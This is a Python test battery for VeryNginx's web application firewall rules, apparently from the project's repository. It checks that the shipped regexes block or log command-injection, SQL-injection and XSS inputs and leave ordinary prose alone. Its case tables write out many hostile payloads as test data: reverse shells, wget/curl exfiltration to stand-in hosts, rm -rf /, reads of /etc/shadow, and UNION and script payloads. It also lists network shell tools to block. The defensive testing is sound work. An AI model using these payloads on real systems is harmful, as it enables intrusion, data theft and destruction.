#!/usr/bin/env python3
"""
VeryNginx v2 - factory WAF rules battery (v17+)
================================================
Behavioral + structural checks against verynginx/configs/waf-rules.default.json.

Why Python: the busted rig stubs ngx.re with *Lua patterns*
(test/v2/spec/spec_helper.lua), so the real PCRE dialect the engine runs in
nginx cannot be executed inside busted. This script re-runs the shipped
patterns under Python `re` (case-insensitive, mirroring the engine's "i"
compile flag in matcher/compare.lua) against a positive/negative case table.
New PCRE constructs are additionally validated against real PCRE before
landing (see /tmp scratch harness convention); the battery pins the
resulting behavior.

KNOWN DIVERGENCE (Python re vs PCRE-byte, affects RCE pins only): Python
treats CJK as \\w (no \\b between a command word and a directly-abutting
CJK char), while PCRE in byte mode treats CJK bytes as non-word (\\b
holds). Cases where CJK directly abuts a command word with no space
("; ssh进去看看", ";id中") are verified against real PCRE instead and are
NOT pinned here; spaced/CJK-after-space shapes behave identically on both
engines and are pinned normally.

Coverage contract (learned the hard way — the v14 rce_0007 review):
  1. Every regex-valued condition in the factory matcher tree compiles.
  2. FP tables MUST exercise every command family in a rule, not just the
     first alternation branch: the v14 release cut only probed the named
     command branch, and the bare-command branch (ls/pwd/id/...) shipped
     block-fast with zero prose coverage — 9/9 prose FPs slipped through.
     Section "per-command FP sweep" generates a prose case for EVERY
     command in the rce command lists and requires both patterns clear.
  3. Review cases are pinned by literal string so a future edit that
     re-breaks them fails loudly (see "review regression pins").
  4. rce_0007/vn_rce_0025 two-tier design: high-risk non-English commands
     block regardless of arguments; everything else logs only with a
     path/flag/URL/sensitive-word argument guard. Accepted misses
     ("; ps aux", "; make install", "; cat passwd without slash is now
     caught by marker word") are asserted as misses, not ignored.
  7. v18 sqli review round: comment-based UNION/SELECT separators (arbitrary
     comment bodies, MySQL conditional comments, -- and #), line comments in
     the tautology gaps, and stacked SELECT after a string breakout as a new
     log-level rule. Pins cover both halves of each precision argument — the
     accept shape AND the prose that must stay clear — plus the conditional-
     comment regression trap and the non-viable same-line '-- -' payload.
  5. P0 review-round fixes (v16: sqli union/select-shape bypasses,
     tautology comment/LIKE gaps, sleep-prefix/info_schema prose FPs,
     xss event/verb-table gaps, ssrf userinfo bypass) each carry their own
     hit + clear pins below; accepted residuals are asserted, not ignored.
  6. v17 RCE rebuild (byte-suppressor bypass + data-URI/CSV FPs): the block
     tier is value-anchored (^SEP) with NO byte-content guard — any negative
     condition on attacker-controlled bytes is a bypass switch, so the
     suppressor is banned by structural assertion, not just by cases. The
     log tier merges the full command list for mid-value recall. Value-start
     SEP + block-cmd is injection-shaped BY DESIGN (even with CJK args);
     the realistic mid-value CJK prose stays clear and is pinned as such.

Run (repo root):  python3 test/v2/factory_rules_battery.py
Exit code 0 = all pass. CI/gate: run alongside busted + luacheck.
"""

import json
import os
import re
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
FACTORY = os.path.join(ROOT, "verynginx", "configs", "waf-rules.default.json")

NEW_EX = r"(?i)^/(?:phpmyadmin|phpminiadmin|adminer)(?:\.php)?(?:/|$)"

# Expected command lists (kept here on purpose: a factory edit that silently
# drops a command from a tier must fail the battery, not pass unnoticed).
BLOCK_CMDS = [
    "rm", "cp", "mv", "chmod", "chown", "dd", "mkfs", "ssh", "scp", "nc", "ncat",
    "netcat", "socat", "tftp", "telnet", "ftp", "mount", "umount", "crontab",
    "nohup", "pkill", "base64", "openssl",
]
NAMED_CMDS = [
    "cmd", "powershell", "bash", "sh", "zsh", "python[0-9.]*", "perl", "ruby", "php[0-9.]*",
    "node", "lua", "gcc", "make", "eval", "exec", "system", "wget", "curl", "cat",
    "head", "tail", "touch", "env", "printenv", "ps", "df", "kill", "ping", "dig",
    "nslookup", "whois", "traceroute", "netstat", "ifconfig", "route",
]
BARE6 = ["ls", "id", "whoami", "uname", "hostname", "pwd"]

FAILURES = []


def check(cond, label):
    if cond:
        print(f"  [PASS] {label}")
    else:
        print(f"  [FAIL] {label}")
        FAILURES.append(label)


def args_pattern(rule):
    def walk(o):
        if isinstance(o, dict):
            if isinstance(o.get("Args"), dict) and "value" in o["Args"]:
                return o["Args"]["value"]
            for v in o.values():
                f = walk(v)
                if f:
                    return f
        elif isinstance(o, list):
            for v in o:
                f = walk(v)
                if f:
                    return f
        return None
    return walk(rule.get("matcher") or {})


def regex_values(matcher):
    """Every operator-≈ string value in the matcher tree."""
    out = []

    def walk(o):
        if isinstance(o, dict):
            if o.get("operator") in ("≈", "!≈") and isinstance(o.get("value"), str):
                out.append(o["value"])
            for v in o.values():
                walk(v)
        elif isinstance(o, list):
            for v in o:
                walk(v)
    walk(matcher)
    return out


def main():
    with open(FACTORY, encoding="utf-8") as f:
        d = json.load(f)
    by = {r["id"]: r for r in d["rules"]}
    r7 = by["vn_rce_0007"]
    r25 = by["vn_rce_0025"]

    # ---- 1. compile-all -------------------------------------------------
    print("== compile: every ≈ regex under re.I ==")
    n = 0
    bad = []
    for r in d["rules"]:
        for pat in regex_values(r.get("matcher") or {}):
            n += 1
            try:
                re.compile(pat, re.I)
            except re.error as e:
                bad.append(f"{r['id']}: {e}")
    check(not bad, f"{n} regexes compile ({'; '.join(bad) if bad else 'ok'})")

    # ---- 2. two-tier rce pair: structure --------------------------------
    print("== rce pair structure ==")
    bp, lp = args_pattern(r7), args_pattern(r25)
    check(r7["action"] == "block" and r7["priority"] == 10,
          "vn_rce_0007 block @pri10")
    check(r25["action"] == "log" and r25["priority"] == 40,
          "vn_rce_0025 log @pri40")
    check(r7["version"] >= 6 and r25["version"] >= 1, "rule versions bumped")
    check("vn_rce_0025" in r7["description"], "rce_0007 description names the companion")
    missing_block = [c for c in BLOCK_CMDS if c not in bp]
    missing_named = [c for c in NAMED_CMDS if c not in lp]
    missing_bare = [c for c in BARE6 if c not in lp]
    check(not missing_block, f"block list present in rce_0007 ({missing_block or 'ok'})")
    check(not missing_named, f"named list present in vn_rce_0025 ({missing_named or 'ok'})")
    check(not missing_bare, f"bare-six present in vn_rce_0025 ({missing_bare or 'ok'})")
    # v17 structural pins for the byte-suppressor incident: the block tier
    # must be value-anchored, NEITHER rce pattern may contain a negative
    # byte-content guard (append-one-byte bypass), and the log tier must
    # carry the merged command list for mid-value recall.
    check(bp.startswith("^"), "vn_rce_0007 block pattern is value-anchored (^)")
    # v19: the v17 check above only recognised ONE literal spelling of the
    # suppressor, so it never saw the English-filler guard "(?!\s*(?:the|is|...)"
    # that shipped in both rce patterns — and that guard is exactly as much of
    # a bypass switch as the removed suppressor was (';mkfs the /dev/sda' and
    # ';rm the -rf /' both passed because of it). Generalise the assertion: any
    # negative lookahead that is followed by attacker-controlled byte classes
    # must appear only inside the whitelisted filler guard, and the filler guard
    # must cover the prose-colliding command list ONLY.
    FILLER = r"(?!\s*(?:the|"
    for rid, pat in (("vn_rce_0007", bp), ("vn_rce_0025", lp)):
        # Every negative lookahead in the pattern, scanned rather than
        # pattern-matched, so a new spelling cannot slip past.
        looks, i = [], 0
        while True:
            j = pat.find("(?!", i)
            if j < 0:
                break
            depth, k = 0, j
            while k < len(pat):
                if pat[k] == "(":
                    depth += 1
                elif pat[k] == ")":
                    depth -= 1
                    if depth == 0:
                        break
                k += 1
            looks.append(pat[j:k + 1])
            i = k + 1
        # "(?![A-Za-z])" after a version digit is a token-boundary assertion,
        # not a payload suppressor: it stops "web2" matching "web", and it
        # cannot be widened by anything the attacker appends. Whitelisted
        # explicitly so the general check above stays strict.
        ALLOWED = ("(?![A-Za-z])",)
        leftover = [o for o in looks
                    if not o.startswith(FILLER) and o not in ALLOWED]
        check(not leftover,
              f"{rid}: no byte suppressor other than the whitelisted filler "
              f"guard ({leftover or 'ok'})")
    # The guard must not creep back onto the commands with no English
    # collision: those six were cleared by inserting the word 'the'.
    NOGUARD = ("mkfs", "crontab", "nohup", "pkill", "base64", "openssl")
    head = ""
    if FILLER in bp:
        head = bp[bp.index(FILLER):].split(")")[0]
    leaked = [c for c in NOGUARD
              if re.search(r"(?:\||\()" + re.escape(c) + r"\b", head)]
    check(not leaked,
          f"filler guard applies only to prose-colliding commands ({leaked or 'ok'})")
    missing_merged = [c for c in BLOCK_CMDS if c not in lp]
    check(not missing_merged,
          f"log tier merges block commands ({missing_merged or 'ok'})")
    for rid, pat in (("vn_rce_0007", bp), ("vn_rce_0025", lp)):
        uris = regex_values(by[rid]["matcher"])
        check(NEW_EX in uris, f"{rid} keeps the admin-path exemption")
    check(d.get("version") == 20, f"file version == 20 (got {d.get('version')})")
    check(len(d["rules"]) == 28, f"28 rules (got {len(d['rules'])})")
    check(by["vn_rce_0007"]["version"] >= 8, "vn_rce_0007 v8 (&& separator, guard split)")
    check(by["vn_rce_0025"]["version"] >= 3, "vn_rce_0025 v3 (&& separator)")
    check(by["vn_sqli_0001"]["version"] >= 8, "vn_sqli_0001 v8 (comment/line-comment separators)")
    check(by["vn_sqli_0002"]["version"] >= 7, "vn_sqli_0002 v7 (line-comment gaps closed)")
    check(by["vn_sqli_0004"]["version"] >= 6, "vn_sqli_0004 v6 (sleep-prefix/info_schema prose fixed)")
    check(by["vn_xss_0004"]["version"] >= 6, "vn_xss_0004 v6 (URI branch added)")
    check(by["vn_xss_0005"]["version"] >= 6, "vn_xss_0005 v6 (handler table 92 -> 116)")
    check(by["vn_xss_0006"]["version"] >= 8, "vn_xss_0006 v8 (code-shape reachability fixed)")
    check(by["vn_rce_0009"]["version"] >= 6, "vn_rce_0009 v6 (dotted-host requirement)")
    check(by["vn_ssrf_0021"]["version"] >= 4, "vn_ssrf_0021 v4 (userinfo bypass closed)")

    bx = re.compile(bp, re.I)
    lg = re.compile(lp, re.I)

    # ---- 2b. hotspot bot rule must require BOTH tool UA and hot path ------
    # A future edit that drops the path branch would turn this into a blanket
    # tool-UA block and break health checks / CI — exactly what vn_bot_0017's
    # description promises not to do.
    hr = by.get("vn_bot_0026")
    check(hr is not None, "vn_bot_0026 factory rule present")
    if hr:
        hm = hr.get("matcher") or {}
        comp = hm.get("Composite") or {}
        check(comp.get("operator") == "AND", "vn_bot_0026 uses AND composite")
        has_ua = any("UserAgent" in c for c in comp.get("conditions", []))
        has_uri = any("URI" in c for c in comp.get("conditions", []))
        check(has_ua and has_uri,
              f"vn_bot_0026 requires both UA and URI branches (ua={has_ua}, uri={has_uri})")
        check(hr.get("action") == "block", "vn_bot_0026 action is block")

    def tier(v):
        if bx.search(v):
            return "block"
        if lg.search(v):
            return "log"
        return None

    # ---- 3. per-command FP sweep (the v14 incident regression) ----------
    # Every command in every tier gets prose cases. Value-start SEP +
    # block-cmd is injection-shaped BY DESIGN since v17 (even with CJK
    # args — the realistic CJK prose is mid-value and stays clear, pinned
    # below); everything else must clear both patterns.
    print("== per-command FP sweep (english filler + CJK) ==")
    sweep_fail = []
    sweep_total = 0
    block_set = set(BLOCK_CMDS)
    NOGUARD_SET = {"mkfs", "crontab", "nohup", "pkill", "base64", "openssl"}
    for cmd in BLOCK_CMDS + NAMED_CMDS + BARE6:
        plain = cmd.replace("[0-9.]*", "")
        if plain in NOGUARD_SET:
            # v19: the filler guard was dropped here on purpose — these six
            # command names are not English words, so the guard bought no
            # precision and cost a one-word bypass (';mkfs the /dev/sda').
            # Their prose forms now hit at the block tier; asserted, not
            # ignored, so the cost of the choice stays visible.
            # The block tier is value-anchored (^), so only the forms that
            # START with the separator can reach it; the mid-value ones stay
            # clear exactly as before and are pinned so that stays true.
            cases = [(f"; {plain} is a test", "block"),
                     (f"; {plain} that file", "block"),
                     (f"; {plain} 777 目录", "block"),
                     (f"wait; {plain} the docs", None),
                     (f"然后; {plain} 看看", None),
                     (f"上传后; {plain} 777 runtime目录就好了", None),
                     (f"备注; {plain} 看看", None)]
        elif plain in block_set:
            cases = [(f"; {plain} is a test", None),
                     (f"; {plain} that file", None),
                     (f"wait; {plain} the docs", None),
                     (f"然后; {plain} 看看", None),
                     (f"上传后; {plain} 777 runtime目录就好了", None),
                     (f"备注; {plain} 看看", None),
                     # value-start CJK + block-cmd: injection-shaped, must HIT.
                     (f"; {plain} 777 目录", "block")]
        else:
            cases = [(f"; {plain} is a test", None),
                     (f"; {plain} 的中文说明", None),
                     (f"wait; {plain} the docs", None),
                     (f"然后; {plain} 看看", None)]
        for prose, want in cases:
            sweep_total += 1
            got = tier(prose)
            if got != want:
                sweep_fail.append(f"{prose!r} want {want} got {got}")
    check(not sweep_fail,
          f"{sweep_total} prose cases as designed "
          f"({'; '.join(sweep_fail[:3]) if sweep_fail else 'ok'})")

    # ---- 4. review regression pins (exact strings from the v15 review) --
    print("== review regression pins ==")
    review_fps = [
        "; ls the results",
        "然后; ls 看看有哪些文件",
        "run this; pwd the file first",
        "I said; id like to know more",
        "; whoami is the shell builtin",
        "; uname the kernel version",
        "; hostname of the box",
        "; pwd is the working dir",
        "; whoami like the manual says",
    ]
    for s in review_fps:
        check(tier(s) is None, f"FP clear: {s!r}")

    # Accepted residual of v19, asserted rather than ignored: for the commands
    # whose names collide with English prose the filler guard survives, and it
    # is a byte-level negative condition — one inserted word clears the whole
    # payload. This is the price of not blocking "; mount the share", and it
    # is why the guard was dropped from the six commands where it bought
    # nothing (pinned as block hits in the block-tier table).
    v19_residual = [
        "; rm the -rf /", "; ssh the server now", "; mount the share",
        "; chmod the file", "; telnet the router", "; cp the sources",
    ]
    for s in v19_residual:
        check(tier(s) is None, f"v19 accepted residual (guard holds): {s!r}")

    review_attacks = [
        ("; chmod 777 /tmp/x", "block"), ("; ssh user@host", "block"),
        ("; scp file host:/tmp", "block"), ("; cp a b", "block"),
        ("; mv a b", "block"), ("; chown root x", "block"),
        ("; nc 10.0.0.1 4444", "block"), ("; openssl enc -in a", "block"),
        ("; socat tcp:10.0.0.1:4444 -", "block"), ("; rm file", "block"),
        ("; cat passwd", "log"),
        # accepted misses by design — command + bare-English-word has no
        # distinguishing shape from prose; recall value below FP cost.
        ("; ps aux", None), ("; nslookup target", None),
        ("; make install", None), ("; mkdir /tmp/x", None),  # mkdir: pre-existing gap
    ]
    for s, want in review_attacks:
        check(tier(s) == want, f"attack {want or 'MISS(accepted)'}: {s!r}")

    # ---- 5. tier attack tables ------------------------------------------
    print("== block-tier attacks (must be 'block') ==")
    block_attacks = [
        "; rm -rf /", "; cp shell.php /var/www/html/", "; chmod u+s /bin/bash",
        "; chown www.www /x", "; dd if=/dev/zero of=/dev/sda", "; mkfs.ext4 /dev/sdb1",
        "; ssh -i ~/.ssh/id_rsa user@10.0.0.1", "; nc -lvp 4444",
        "; ncat -e /bin/sh 10.0.0.1 4444", "; netcat 10.0.0.1 4444",
        "; tftp 10.0.0.1 get /etc/passwd", "; telnet 10.0.0.1 23",
        "; ftp 10.0.0.1", "; mount -t nfs 10.0.0.1:/x /mnt", "; umount /var/www",
        "; crontab -e", "; nohup ./x.sh &", "; pkill -f nginx", "; base64 /etc/shadow",
        "| ssh root@1.2.3.4", "$(rm -rf /)", ";chown www.www /x",
        # v19 separator set: '&' is the connector attackers reach for after
        # ';', and every one of these used to walk past a block rule.
        "&&rm -rf /", "&& rm -rf /", "&chmod 777 /tmp/x", "&& chmod 777 /tmp/x",
        "&& nc -e /bin/sh 1.2.3.4 4444", "&& openssl s_client",
        # v19 filler-guard split: these six no longer carry the English-word
        # guard, because for them it was a one-word bypass and no precision.
        "; mkfs the /dev/sda", "; crontab the -e", "; pkill the -f nginx",
        "; nohup the ./x.sh &", "; base64 the -d", "; openssl the enc",
    ]
    for s in block_attacks:
        check(tier(s) == "block", f"block hits: {s!r}")

    print("== log-tier attacks (must be 'log', never 'block') ==")
    # v19: the log tier gained the same separator set, which is where its
    # recall jump comes from — '&&cat /etc/passwd' matches neither tier before.
    for s in ["&&cat /etc/passwd", "a&&cat /etc/passwd", "&&wget http://e.example/x.sh|sh",
              "&& curl http://e.example/x.sh", "x && id"]:
        check(tier(s) == "log", f"log hits: {s!r}")
    log_attacks = [
        "; cat /etc/passwd", "; head -5 /etc/shadow", "; tail /var/log/auth.log",
        "; curl http://evil.example/x.sh", "; wget http://evil.example/payload",
        "; wget --post-file=/etc/passwd http://evil.example/",
        "x=$(curl evil.com/x.sh)", "; php -r system('id');", "; php8 -r 'id';",
        "; bash /tmp/x.sh", "; sh -c 'uname -a'", "; zsh /tmp/x",
        "; python3 -m http.server 8000", "; python -c 'import os;os.id()'",
        ";cat</etc/passwd", ";cat$IFS/etc/passwd", "; env PATH=/tmp",
        "; printenv SECRET_KEY", "; kill -9 1234", "; ping -c 4 10.0.0.1",
        "; dig @10.0.0.1 evil.example", "; nslookup evil.example.com",
        "; whois evil.example", "; traceroute 10.0.0.1", "; netstat -lntp",
        "; ifconfig eth0", "; route -n", "; node -e 'require(\"child_process\").exec(\"id\")'",
        "; lua os.execute('id')", "; gcc /tmp/x.c -o /tmp/x", "; make -C /tmp install",
        "; eval('id')", "; system('id')", "; exec /bin/sh", "; touch /tmp/shell.php",
        "; perl -e 'system \"id\"'", "; ruby -e 'exec \"id\"'",
        ";id", "; whoami", "; ls -la /var/www", "; pwd", "; uname -a",
        "; hostname -I", "`id`", "$(whoami)", "${ls}", "1;id", ";id;",
    ]
    for s in log_attacks:
        got = tier(s)
        check(got == "log", f"log hits (got {got}): {s!r}")

    # ---- 6. prose battery (beyond the per-command sweep) ----------------
    print("== curated prose battery ==")
    prose_fps = [
        "; cat is a pet", "wait; curl the docs", "ok; php 8.3",
        "他说：; cat 是宠物", "resume; head shoulders", "note; rm that file",
        "wait; curl me later", "alice;id=5", "; cat", "; touch base",
        "装完面板; ssh 端口改掉", "上传后; chmod 777 runtime目录就好了",
        "先; ls 看目录结构", "跑一下; curl测个速就出来", "用; cat 读文件内容",
        "; mount the share", "; telnet the router", "; dd the disk",
        "; nc so what", "test; env is loaded",
        "; df the disk usage", "; make sure to install", "; ps the process list",
        # v17 INTENTIONAL FLIPS (were clear under the v15 byte-suppressor,
        # which turned out to be a universal bypass switch): value-start SEP
        # + block-cmd is injection-shaped even with CJK args. Pinned as HIT:
        # "; chmod 777 目录" hits block on both engines (spaced, \\b holds).
        # "; ssh 进去看看" (spaced twin) hits block on both engines; the
        # unspaced twin "; ssh进去看看" also hits block on the engine but is
        # unpinnable in this Python rig (\\b divergence, see header).
        # "; base64 编码" / "; openssl 生成证书": same flip class.
        # The realistic mid-value twins ("上传后; chmod ...", "装完面板; ssh ...")
        # stay clear and are pinned above.
        # "; chmod 777 目录" / "; ssh 进去看看" live here as documentation of
        # the old suppressor-era strings; their spaced forms are asserted below.
    ]
    for s in prose_fps:
        got = tier(s)
        check(got is None, f"prose clear (got {got}): {s!r}")

    # ---- 6b. v17 RCE rebuild pins -------------------------------------
    # Byte-suppressor bypass closed: trailing high bytes must NOT clear.
    print("== v17 bypass-closed pins ==")
    for p, want in [("; rm -rf /", "block"), ("; ssh user@host", "block"),
                    ("; cp shell.php /var/www/html/x", "block"),
                    ("; mkfs.ext4 /dev/sda", "block"),
                    ("; crontab -e", "block"),
                    ("; nc -e /bin/sh 10.0.0.1 4444", "block"),
                    ("; socat tcp:10.0.0.1:4444 exec:bash", "block"),
                    ("; cat /etc/passwd", "log"),
                    ("; wget http://evil.example/x.sh", "log")]:
        check(tier(p) == want, f"attack {want}: {p!r}")
        for suffix in (" ", "€"):
            check(tier(p + suffix) == want, f"attack+byte {want}: {(p + suffix)!r}")
            check(tier(p + " " + suffix) == want, f"attack+space+byte {want}: {(p + ' ' + suffix)!r}")
        check(tier(p + " 备注") == want, f"attack+CJK-comment {want}: {(p + ' 备注')!r}")
    for suffix in (" ", "€"):
        check(tier(";id" + suffix) == "log", f"bare-id+byte logs: {';id' + suffix!r}")
    check(tier(";id 备注") is None, "bare-id + CJK words stays clear (like '; ls 看看')")
    # Value-start SEP + block-cmd flips (v15 suppressor hid these).
    check(tier("; chmod 777 目录") == "block", "flip: value-start chmod+CJK blocks")
    check(tier("; ssh 进去看看") == "block", "flip: value-start ssh+CJK blocks")
    check(tier("; base64 编码") == "block", "flip: value-start base64+CJK blocks")
    check(tier("; openssl 生成证书") == "block", "flip: value-start openssl+CJK blocks")
    # Mid-value injections keep their tier through the merged log list.
    for s in ["go; ssh user@host", "go; rm -rf /tmp/x", "x; chmod 777 /tmp/x",
              "pre; cat /etc/passwd post", "注; rm -rf /"]:
        check(tier(s) == "log", f"mid-value logs: {s!r}")
    # data-URI / CSV shapes: never block. png/svg clear both tiers; jpeg
    # carries '/' in the base64 alphabet and may log (accepted noise).
    print("== v17 data-URI / CSV pins ==")
    for s in ["src=data:image/png;base64,iVBORw0KGgo=",
              "src=data:image/svg+xml;base64,PHN2Zy8+",
              "a;rm,b", "a;mount,b", "a;ssh,b", "disk;mount,size",
              '{"note":"a;rm,b"}']:
        check(tier(s) is None, f"data/CSV clear: {s!r}")
    check(tier("src=data:image/jpeg;base64,/9j/4AAQSkZJRg==") == "log",
          "jpeg data-URI may log (accepted noise), never blocks")

    # ---- 8. P0 review-round fixes (v16) ----------------------------------
    # Each P0 finding carries hit + clear pins. Accepted residuals are
    # asserted (not silently dropped) with the reason inline.
    print("== P0 review-round fixes (v16) ==")

    def uri_attack_pattern(rule):
        """First URI ≈ value that is NOT the phpMyAdmin exemption."""
        found = []

        def walk(o):
            if isinstance(o, dict):
                if (isinstance(o.get("URI"), dict)
                        and o["URI"].get("operator") == "≈"
                        and isinstance(o["URI"].get("value"), str)
                        and "phpmyadmin" not in o["URI"]["value"].lower()):
                    found.append(o["URI"]["value"])
                for v in o.values():
                    walk(v)
            elif isinstance(o, list):
                for v in o:
                    walk(v)
        walk(rule.get("matcher") or {})
        return found[0] if found else None

    def pin(regex, cases, rid):
        for s, want in cases:
            got = bool(regex.search(s))
            check(got == want, f"[{rid}] {'hit' if want else 'clear'}: {s!r}")

    pin(re.compile(args_pattern(by["vn_sqli_0001"]), re.I), [
        ("id=1 UNION SELECT *", True),
        ("1 UNION(SELECT password FROM users)", True),
        ("1 UNION DISTINCT SELECT * FROM users", True),
        ("id=1 union select name from t", True),
        ("1' UNION SELECT password FROM users --", True),
        ("1 UNION ALL SELECT 1,2,3", True),
        ("1 union select null,null from t", True),
        ("our union select committee from each shop", False),
        ("the credit union select rates from the table daily", False),
        ("The UNION SELECT statement retrieves rows from a table", False),
        # Accepted residual: bare leading-digit marker + plain words, no
        # param-name '=' nearby. Real traffic carries 'name=' before the
        # value (covered by the backward-marker branch); sqlmap probes use
        # NULL (covered by the strong branch).
        ("1 union select name from t", False),
        # v18: SQL comments as UNION/SELECT separators.
        ("1' UNION/*x*/SELECT 1,2,3", True),
        ("1' UNION-- -\nSELECT 1,2,3", True),
        ("1' UNION--\nSELECT 1,2,3", True),
        ("1' UNION#\nSELECT 1,2,3", True),
        ("1' UNION#x\nSELECT 1,2,3", True),
        # Same reason as the accepted miss below: the SELECT sits on the
        # commented-out remainder of the line.
        ("-1' UNION/**/-- -SELECT 1,2,3", False),
        ("1'/*x*/UNION-- -\nSELECT 1,2,3", True),
        # v18 trap guard: v16 made /*!50000SELECT*/ match by letting the
        # character class eat /,*,! and the digits. A naive "swallow whole
        # comments" separator would delete the SELECT and regress this.
        ("1' UNION/*!50000SELECT*/ 1,2,3", True),
        ("1' UNION/**!50000*/SELECT 1,2,3", True),
        ("1' UnIoN/*!40000SeLeCt*/1,2,3", True),
        # '--' must have an empty body: MySQL honours only that, and a word
        # after the dashes is prose ("union -- select 3 items").
        ("the union -- select 3 items from the list", False),
        ("press go -- select 5 rows from the table below", False),
        ("union-- select 4 names from the roster", False),
        ("please union the lists and select one option from the menu", False),
        ("trade union will select 5 delegates from the union", False),
        ("the credit union select rates from the table daily", False),
        # Accepted misses, asserted not ignored: '-- -' followed by SELECT on
        # the SAME line is not a working payload (MySQL comments out the rest
        # of the line), and NUL is rejected inside a query.
        ("1' UNION-- -SELECT 1,2,3", False),
        ("1' union\x00select 1,2,3", False),
    ], "vn_sqli_0001")

    pin(re.compile(args_pattern(by["vn_sqli_0002"]), re.I), [
        ("1' OR 1=1", True),
        ("1' OR/**/1=1-- ", True),
        ("'/**/OR/**/1=1-- ", True),
        ("' OR 'a' LIKE 'a", True),
        ("1 OR 1 LIKE 1", True),
        ("1 OR 1 IN (1,2)", True),
        ("1 OR 1 BETWEEN 1 AND 2", True),
        ("1 OR 2=2", True),
        ("x' || '1'='1", True),
        ("' OR 'a'='a", True),
        ("cats or dogs, 1<2", False),
        ("do you like tea or coffee", False),
        # v18: line comments in the gaps around the comparison.
        ("' OR-- -\n1=1-- -", True),
        ("' or#\n1=1#", True),
        ("1 AND-- -\n1=1", True),
        ("cats and dogs 3", False),
        # Known FP (P1, block): "bake 30 min or 1<2 hours" still hits.
        # Pinned in prose, not asserted, pending a value-shape guard.
    ], "vn_sqli_0002")

    # vn_sqli_0003 had no behavioural pins at all before v18; its verb list is
    # the reason the rule stays at log, so pin both sides explicitly.
    pin(re.compile(args_pattern(by["vn_sqli_0003"]), re.I), [
        ("id=1; DROP TABLE users", True),
        ("id=1;TRUNCATE TABLE t", True),
        ("1; exec master..xp_cmdshell", True),
        ("1&&insert into t values(1)", True),
        ("1; grant all on *.* to x", True),
        # These DO hit — that is precisely why the action is log, not block.
        # Pinned as hits so nobody "fixes" the pattern into a block rule by
        # accident, and so the cost of promoting it stays visible.
        ("wait; create an account now", True),
        ("ok; update: fixed in v2", True),
        ("steps 3; delete the old rows", True),
        # SELECT-stacked is not this rule's job: vn_sqli_0003 has no select
        # verb, so it must stay clear and let vn_sqli_0005 / vn_sqli_0001 own it.
        ("1'; SELECT password FROM users", False),
    ], "vn_sqli_0003")

    # vn_sqli_0005 (v18, ships at log): stacked query after a string breakout.
    pin(re.compile(args_pattern(by["vn_sqli_0005"]), re.I), [
        ("1'; SELECT password FROM users-- -", True),
        ("1'; select * from admin", True),
        ("1; select id,name from users", True),
        ("' OR 1=1; SELECT 1,2,3", True),
        ("1'; select/**/1,2,3", True),
        ("1); select * from t", True),
        ("x'; update users set admin=1 where id=2", True),
        ("1'; insert into users values(1,'a')", True),
        ("1';\nSELECT\n* from admin", True),
        # Precision comes from the SQL-ish char before ';' AND a column shape
        # after the verb; both halves are load-bearing.
        ("click; select a plan from the menu", False),
        ("steps 3; select the checkbox to continue", False),
        ("hint: union; select one from a to z", False),
        ("press; select all and copy", False),
        ("1; select the right font from the list below", False),
        ("\u5907\u6ce8; \u8bf7 select \u59d3\u540d from \u540d\u5355", False),
        ("the plugin will select and insert the row automatically", False),
        # Left to other rules on purpose: UNION-stacked is vn_sqli_0001's
        # (it matches with or without the semicolon), DDL/DML verbs are
        # vn_sqli_0003's.
        ("'; union select 1,2,3", False),
        ("1'; DROP TABLE users", False),
    ], "vn_sqli_0005")

    pin(re.compile(args_pattern(by["vn_sqli_0004"]), re.I), [
        ("1' AND SLEEP(5)--+", True),
        ("x=(SLEEP(5))", True),
        ("1 AND BENCHMARK(1000000,MD5(1))", True),
        ("1' AND GET_LOCK('x',5)--", True),
        ("1 UNION SELECT * FROM information_schema.tables", True),
        ("1 AND UPDATEXML(1,2,3)--", True),
        ("' AND CHAR(105,110)--", True),
        ("1 UNION SELECT UNHEX(41)--", True),
        ("1 AND CONCAT('a','b')--", True),
        ("' WAITFOR DELAY '0:0:5'--", True),
        ("EXEC xp_cmdshell 'dir'", True),
        ("1;EXEC xp_cmdshell('dir')", True),
        ("1 AND SLEEP(5) FROM users", True),
        ('he said "sleep(8)" every night', False),
        ("where to sleep(nearby) on road trips", False),
        ("query information_schema.tables for columns", False),
        ("I need sleep(8 hours) daily", False),
        ("use waitfor delay to pause", False),
        ("enable xp_cmdshell on the server", False),
        ("the information_schema database stores metadata", False),
        ("error 0x80004005 on boot", False),
        ("call updatexml( to modify xml", False),
    ], "vn_sqli_0004")

    pin(re.compile(args_pattern(by["vn_xss_0005"]), re.I), [
        ("<svg onload=alert(1)>", True),
        ("<img src=x onerror=alert(1)>", True),
        ("<svg><animate onbegin=alert(1)>", True),
        ("<details open ontoggle=alert(1)>", True),
        ("<body onpointerenter=alert(1)>", True),
        ("<div onanimationend=alert(1)>", True),
        ('<div onclick/**/="x">', True),
        ("<svg/onload=alert(1)>", True),
        ("<form onformdata=alert(1)>", True),
        ("discussion of the onload attribute here", False),
        # Known FP (P1, block; gray-logged on prod): bare prose 'onclick='.
        # Asserted as HIT so a silent behavior change fails loudly; fix
        # requires an attribute-breakout-safe context guard, not a '<' prefix.
        ('discussion of "onclick=" attribute here', True),
    ], "vn_xss_0005")

    xss6_args = args_pattern(by["vn_xss_0006"])
    xss6_uri = uri_attack_pattern(by["vn_xss_0006"])
    check(xss6_uri == xss6_args, "vn_xss_0006 URI and Args branches share one value")
    pin(re.compile(xss6_args, re.I), [
        ("javascript:alert(1)", True),
        ("JaVaScRiPt:alert(1)", True),
        ('javascript:Function("alert(1)")()', True),
        ("javascript:setTimeout(alert(1))", True),
        ("javascript:fetch(1)", True),
        ("javascript:import(1)", True),
        ("javascript:top['al'+'ert'](1)", True),
        ("javascript:void(0)", True),
        ("javascript:eval(name)", True),
        ("java\tScript:alert(1)", True),
        ("data:text/html,<script>alert(1)</script>", True),
        ("data:text/html;base64,PHNjcmlwdA==", True),
        ("please javascript:confirm your email address", False),
        ("javascript:visit our site (link)", False),
        ("see the javascript: URL scheme", False),
        # Accepted residuals: vbscript: (IE-dead) and HTML-entity-encoded
        # schemes (no entity decoding on the match path).
        ("vbscript:msgbox(1)", False),
    ], "vn_xss_0006")
    if xss6_uri:
        pin(re.compile(xss6_uri, re.I), [
            ("javascript:alert(1)", True),
            ("please javascript:confirm your email address", False),
        ], "vn_xss_0006/uri")

    # v19 reachability pins. v16 put the code-shape branches behind a
    # zero-width lookahead pinned to the first character after the colon, so
    # one space of padding disabled the whole rule. These are the exact shapes
    # that slipped through, plus the template-literal call that a naive
    # "identifier then (" rewrite loses.
